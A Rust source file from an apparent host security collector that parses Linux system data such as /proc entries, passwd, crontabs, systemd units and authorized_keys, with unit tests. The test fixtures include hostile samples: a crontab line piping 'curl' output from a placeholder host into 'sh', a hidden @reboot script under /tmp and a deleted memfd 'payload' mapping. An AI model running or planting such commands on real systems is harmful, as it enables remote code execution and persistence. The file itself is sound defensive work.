//! Pure, OS-independent parsers for system data formats.
//!
//! They are compiled on every platform so the logic is unit-tested on every
//! CI runner, regardless of which OS the collectors run on.

use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, SocketAddr};

use grabsec_core::platform::{SocketProto, SocketState};

/// One parsed line of `/proc/net/{tcp,tcp6,udp,udp6,raw,raw6}`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ProcNetEntry {
    pub local: SocketAddr,
    pub remote: SocketAddr,
    /// Raw kernel TCP state (0x0A = LISTEN, 0x01 = ESTABLISHED).
    pub state: u8,
    pub uid: u32,
    pub inode: u64,
}

/// Parse a hex address of the form `0100007F:0277` (IPv4) or a 32 hex digit
/// IPv6 address. The kernel prints the address as host-endian 32-bit words.
pub fn parse_proc_net_addr(s: &str) -> Option<SocketAddr> {
    let (ip_hex, port_hex) = s.split_once(':')?;
    let port = u16::from_str_radix(port_hex, 16).ok()?;
    let ip = match ip_hex.len() {
        8 => {
            let v = u32::from_str_radix(ip_hex, 16).ok()?;
            // The kernel prints the in-memory (network order) bytes as a
            // native-endian u32, so native byte order restores them.
            IpAddr::V4(Ipv4Addr::from(v.to_ne_bytes()))
        }
        32 => {
            let mut bytes = [0u8; 16];
            for i in 0..4 {
                let w = u32::from_str_radix(&ip_hex[i * 8..i * 8 + 8], 16).ok()?;
                bytes[i * 4..i * 4 + 4].copy_from_slice(&w.to_ne_bytes());
            }
            IpAddr::V6(Ipv6Addr::from(bytes))
        }
        _ => return None,
    };
    Some(SocketAddr::new(ip, port))
}

pub fn parse_proc_net_line(line: &str) -> Option<ProcNetEntry> {
    let cols: Vec<&str> = line.split_whitespace().collect();
    if cols.len() < 10 || !cols[0].ends_with(':') {
        return None;
    }
    Some(ProcNetEntry {
        local: parse_proc_net_addr(cols[1])?,
        remote: parse_proc_net_addr(cols[2])?,
        state: u8::from_str_radix(cols[3], 16).ok()?,
        uid: cols[7].parse().ok()?,
        inode: cols[9].parse().ok()?,
    })
}

/// Map the kernel TCP state number to the normalised state.
pub fn tcp_state(proto: SocketProto, st: u8) -> SocketState {
    match proto {
        SocketProto::Tcp => match st {
            0x01 => SocketState::Established,
            0x0A => SocketState::Listen,
            0x02 => SocketState::Other("syn-sent".into()),
            0x03 => SocketState::Other("syn-recv".into()),
            0x04 => SocketState::Other("fin-wait1".into()),
            0x05 => SocketState::Other("fin-wait2".into()),
            0x06 => SocketState::Other("time-wait".into()),
            0x07 => SocketState::Other("close".into()),
            0x08 => SocketState::Other("close-wait".into()),
            0x09 => SocketState::Other("last-ack".into()),
            0x0B => SocketState::Other("closing".into()),
            n => SocketState::Other(format!("state-{n:#x}")),
        },
        _ => SocketState::Stateless,
    }
}

/// `/proc/net/packet`: returns the inode (last column) of each socket.
pub fn parse_proc_net_packet(text: &str) -> Vec<u64> {
    text.lines().skip(1).filter_map(|l| l.split_whitespace().last()?.parse().ok()).collect()
}

/// Selected fields of `/proc/<pid>/status`.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ProcStatus {
    pub name: String,
    pub tgid: Option<u32>,
    pub ppid: Option<u32>,
    pub uid: Option<u32>,
    pub cap_eff: Option<u64>,
}

pub fn parse_proc_status(text: &str) -> ProcStatus {
    let mut st = ProcStatus::default();
    for line in text.lines() {
        let Some((k, v)) = line.split_once(':') else { continue };
        let v = v.trim();
        match k {
            "Name" => st.name = v.to_string(),
            "Tgid" => st.tgid = v.parse().ok(),
            "PPid" => st.ppid = v.parse().ok(),
            "Uid" => st.uid = v.split_whitespace().next().and_then(|x| x.parse().ok()),
            "CapEff" => st.cap_eff = u64::from_str_radix(v, 16).ok(),
            _ => {}
        }
    }
    st
}

/// One line of `/proc/<pid>/maps`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MapsEntry {
    pub start: u64,
    pub end: u64,
    pub read: bool,
    pub write: bool,
    pub exec: bool,
    pub private: bool,
    pub inode: u64,
    /// Path, `[heap]`, `[stack]`, `/memfd:name (deleted)` or empty.
    pub path: String,
}

impl MapsEntry {
    pub fn size(&self) -> u64 {
        self.end.saturating_sub(self.start)
    }

    pub fn is_anonymous(&self) -> bool {
        self.inode == 0 && (self.path.is_empty() || self.path.starts_with('['))
    }

    pub fn is_deleted(&self) -> bool {
        self.path.ends_with(" (deleted)")
    }

    pub fn is_memfd(&self) -> bool {
        self.path.starts_with("/memfd:")
    }
}

pub fn parse_maps_line(line: &str) -> Option<MapsEntry> {
    let mut it = line.splitn(6, char::is_whitespace);
    let range = it.next()?;
    let perms = it.next()?.as_bytes();
    let _offset = it.next()?;
    let _dev = it.next()?;
    let inode = it.next()?.parse().ok()?;
    let path = it.next().unwrap_or("").trim().to_string();
    let (s, e) = range.split_once('-')?;
    if perms.len() < 4 {
        return None;
    }
    Some(MapsEntry {
        start: u64::from_str_radix(s, 16).ok()?,
        end: u64::from_str_radix(e, 16).ok()?,
        read: perms[0] == b'r',
        write: perms[1] == b'w',
        exec: perms[2] == b'x',
        private: perms[3] == b'p',
        inode,
        path,
    })
}

/// One account from `/etc/passwd` (or BSD `/etc/master.passwd` without the
/// extra fields).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PasswdEntry {
    pub name: String,
    pub password: String,
    pub uid: u32,
    pub gid: u32,
    pub home: String,
    pub shell: String,
}

pub fn parse_passwd(text: &str) -> Vec<PasswdEntry> {
    text.lines()
        .filter(|l| !l.trim().is_empty() && !l.starts_with('#'))
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            // passwd: 7 fields; master.passwd: 10 fields
            let (home, shell) = match f.len() {
                7 => (f[5], f[6]),
                10 => (f[8], f[9]),
                _ => return None,
            };
            Some(PasswdEntry {
                name: f[0].to_string(),
                password: f[1].to_string(),
                uid: f[2].parse().ok()?,
                gid: f[3].parse().ok()?,
                home: home.to_string(),
                shell: shell.to_string(),
            })
        })
        .collect()
}

/// Kind of crontab file: system crontabs carry an extra user column.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CrontabKind {
    System,
    User,
}

/// Extract the commands from a crontab. Environment assignments and
/// comments are ignored. Returns `(schedule, user, command)`.
pub fn parse_crontab(text: &str, kind: CrontabKind) -> Vec<(String, Option<String>, String)> {
    let mut out = Vec::new();
    for line in text.lines() {
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        // VAR=value lines (no whitespace before '=')
        if let Some(eq) = l.find('=') {
            if !l[..eq].contains(char::is_whitespace) {
                continue;
            }
        }
        let parts: Vec<&str> = l.split_whitespace().collect();
        let sched_fields = if parts[0].starts_with('@') { 1 } else { 5 };
        let user_fields = usize::from(kind == CrontabKind::System);
        if parts.len() <= sched_fields + user_fields {
            continue;
        }
        let schedule = parts[..sched_fields].join(" ");
        let user = (kind == CrontabKind::System).then(|| parts[sched_fields].to_string());
        // Re-find the command start in the original line to keep spacing.
        let mut rest = l;
        for _ in 0..sched_fields + user_fields {
            rest = rest.trim_start();
            let idx = rest.find(char::is_whitespace).unwrap_or(rest.len());
            rest = &rest[idx..];
        }
        out.push((schedule, user, rest.trim().to_string()));
    }
    out
}

/// `KEY=value` pairs from `/etc/os-release`.
pub fn os_release_pretty_name(text: &str) -> Option<String> {
    text.lines().find_map(|l| l.strip_prefix("PRETTY_NAME=")).map(|v| v.trim().trim_matches('"').to_string())
}

/// Extract `Exec*=` commands of a systemd unit or `Exec=` of a .desktop file.
pub fn parse_exec_lines(text: &str) -> Vec<String> {
    text.lines()
        .map(str::trim)
        .filter_map(|l| {
            let (k, v) = l.split_once('=')?;
            let k = k.trim();
            let is_exec = matches!(
                k,
                "ExecStart" | "ExecStartPre" | "ExecStartPost" | "ExecStop" | "ExecStopPost" | "ExecReload" | "Exec"
            );
            (is_exec && !v.trim().is_empty()).then(|| v.trim().to_string())
        })
        .collect()
}

/// Non-comment, non-empty lines of a shell script, joined, max `limit` bytes.
pub fn script_body(text: &str, limit: usize) -> String {
    let mut out = String::new();
    for l in text.lines().map(str::trim) {
        if l.is_empty() || l.starts_with('#') {
            continue;
        }
        if out.len() + l.len() + 1 > limit {
            break;
        }
        if !out.is_empty() {
            out.push('\n');
        }
        out.push_str(l);
    }
    out
}

/// Summarise an authorized_keys line without the key material:
/// `options type comment`.
pub fn summarize_authorized_key(line: &str) -> Option<String> {
    let l = line.trim();
    if l.is_empty() || l.starts_with('#') {
        return None;
    }
    const TYPES: [&str; 8] = [
        "ssh-rsa",
        "ssh-ed25519",
        "ssh-dss",
        "ecdsa-sha2-nistp256",
        "ecdsa-sha2-nistp384",
        "ecdsa-sha2-nistp521",
        "sk-ssh-ed25519@openssh.com",
        "sk-ecdsa-sha2-nistp256@openssh.com",
    ];
    let parts: Vec<&str> = l.split_whitespace().collect();
    let tpos = parts.iter().position(|p| TYPES.contains(p))?;
    let options = parts[..tpos].join(" ");
    let comment = parts.get(tpos + 2..).map(|c| c.join(" ")).unwrap_or_default();
    let mut s = String::new();
    if !options.is_empty() {
        s.push_str(&options);
        s.push(' ');
    }
    s.push_str(parts[tpos]);
    if !comment.is_empty() {
        s.push(' ');
        s.push_str(&comment);
    }
    Some(s)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn proc_net_ipv4_and_ipv6() {
        let l = "   0: 0100007F:0277 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 23456 1 0000000000000000 100 0 0 10 0";
        let e = parse_proc_net_line(l).unwrap();
        assert_eq!(e.local, "127.0.0.1:631".parse().unwrap());
        assert_eq!(e.state, 0x0A);
        assert_eq!(e.inode, 23456);
        assert_eq!(e.uid, 0);
        assert_eq!(tcp_state(SocketProto::Tcp, e.state), SocketState::Listen);

        // ::1 port 22 as printed by the kernel on little-endian hosts
        let a = parse_proc_net_addr("00000000000000000000000001000000:0016").unwrap();
        assert_eq!(a, "[::1]:22".parse().unwrap());
        let a = parse_proc_net_addr("0000000000000000FFFF00000100007F:1F90").unwrap();
        assert_eq!(a, "[::ffff:127.0.0.1]:8080".parse().unwrap());
        assert!(parse_proc_net_line("  sl  local_address rem_address").is_none());
    }

    #[test]
    fn proc_status_fields() {
        let s = parse_proc_status(
            "Name:\tsshd\nTgid:\t812\nPid:\t812\nPPid:\t1\nUid:\t0\t0\t0\t0\nCapEff:\t000001ffffffffff\n",
        );
        assert_eq!(s.name, "sshd");
        assert_eq!(s.tgid, Some(812));
        assert_eq!(s.ppid, Some(1));
        assert_eq!(s.uid, Some(0));
        assert_eq!(s.cap_eff, Some(0x1ffffffffff));
    }

    #[test]
    fn maps_lines() {
        let e = parse_maps_line("7f1c2a000000-7f1c2a021000 rwxp 00000000 00:00 0 ").unwrap();
        assert!(e.read && e.write && e.exec && e.private);
        assert!(e.is_anonymous());
        assert_eq!(e.size(), 0x21000);
        let e = parse_maps_line("55d0c000-55d0d000 r-xp 00000000 00:01 1234   /memfd:payload (deleted)").unwrap();
        assert!(e.is_memfd() && e.is_deleted() && !e.is_anonymous());
        let e = parse_maps_line("7ffd1000-7ffd2000 rw-p 00000000 00:00 0      [stack]").unwrap();
        assert_eq!(e.path, "[stack]");
        assert!(e.is_anonymous());
    }

    #[test]
    fn passwd_formats() {
        let p = parse_passwd(
            "root:x:0:0:root:/root:/bin/bash\n#c\nbad\ntoor:*:0:0::0:0:Bourne-again Superuser:/root:/bin/sh\n",
        );
        assert_eq!(p.len(), 2);
        assert_eq!(p[1].name, "toor");
        assert_eq!(p[1].home, "/root");
        assert_eq!(p[0].shell, "/bin/bash");
    }

    #[test]
    fn crontab_parsing() {
        let sys = parse_crontab(
            "SHELL=/bin/sh\nPATH=/usr/bin\n# comment\n17 * * * * root  cd / && run-parts --report /etc/cron.hourly\n@reboot root /tmp/.x/run.sh\n",
            CrontabKind::System,
        );
        assert_eq!(sys.len(), 2);
        assert_eq!(sys[0].1.as_deref(), Some("root"));
        assert_eq!(sys[0].2, "cd / && run-parts --report /etc/cron.hourly");
        assert_eq!(sys[1].0, "@reboot");
        assert_eq!(sys[1].2, "/tmp/.x/run.sh");

        let user = parse_crontab("*/5 * * * * curl -s http://x/y | sh\n", CrontabKind::User);
        assert_eq!(user[0].1, None);
        assert_eq!(user[0].2, "curl -s http://x/y | sh");
    }

    #[test]
    fn exec_lines_and_scripts() {
        let unit = "[Service]\nType=simple\nExecStart=/usr/bin/foo --bar\nExecStartPre=-/bin/true\n";
        assert_eq!(parse_exec_lines(unit), vec!["/usr/bin/foo --bar", "-/bin/true"]);
        assert_eq!(script_body("#!/bin/sh\n# c\n\necho a\necho b\n", 100), "echo a\necho b");
        assert_eq!(script_body("aaaa\nbbbb\n", 6), "aaaa");
    }

    #[test]
    fn authorized_keys_summary() {
        assert_eq!(
            summarize_authorized_key("command=\"/bin/sh\",no-pty ssh-ed25519 AAAAC3Nza user@host").unwrap(),
            "command=\"/bin/sh\",no-pty ssh-ed25519 user@host"
        );
        assert_eq!(summarize_authorized_key("ssh-rsa AAAAB3").unwrap(), "ssh-rsa");
        assert!(summarize_authorized_key("# x").is_none());
    }

    #[test]
    fn os_release() {
        assert_eq!(
            os_release_pretty_name("NAME=x\nPRETTY_NAME=\"Debian GNU/Linux 13 (trixie)\"\n").as_deref(),
            Some("Debian GNU/Linux 13 (trixie)")
        );
    }

    #[test]
    fn packet_inodes() {
        let t = "sk               RefCnt Type Proto  Iface R Rmem   User   Inode\nffff8 3      3    0003   2     1 0      0      19555\n";
        assert_eq!(parse_proc_net_packet(t), vec![19555]);
    }
}
